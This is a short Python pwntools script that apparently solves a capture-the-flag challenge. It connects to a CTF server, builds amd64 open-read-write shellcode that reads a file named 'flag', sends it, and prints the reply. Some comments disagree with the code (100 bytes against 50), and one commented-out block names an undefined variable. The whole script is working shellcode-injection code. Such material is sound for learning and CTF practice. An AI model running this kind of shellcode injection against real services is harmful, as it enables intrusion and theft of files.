from pwn import *

# Set architecture
context.arch = 'amd64' # important for generating the shellcode

# Connection details
HOST = 'svtctf.m0lecon.it'
PORT = 13410

# Establish connection
io = remote(HOST, PORT)

# Receive the banner/menu (receive multiple lines or until prompt)
print(io.recv(timeout=2).decode())


# Receive response
print(io.recv(timeout=2).decode())


# Generate ORW shellcode
sc = shellcraft.open('flag')           # Open the flag file
sc += shellcraft.read(3, 'rsp', 50)       # Read 100 bytes from fd 3 to stack
sc += shellcraft.write(1, 'rsp', 50)      # Write 100 bytes from stack to stdout

shellcode = asm(sc)

# # Send payload length
# io.sendline(str(len(payload)).encode())

# # Receive response
# print(io.recv(timeout=2).decode())

# Send the shellcode (no extra newline needed)
io.send(shellcode)

# Receive all output including the flag
print(io.recvall(timeout=3))

io.close()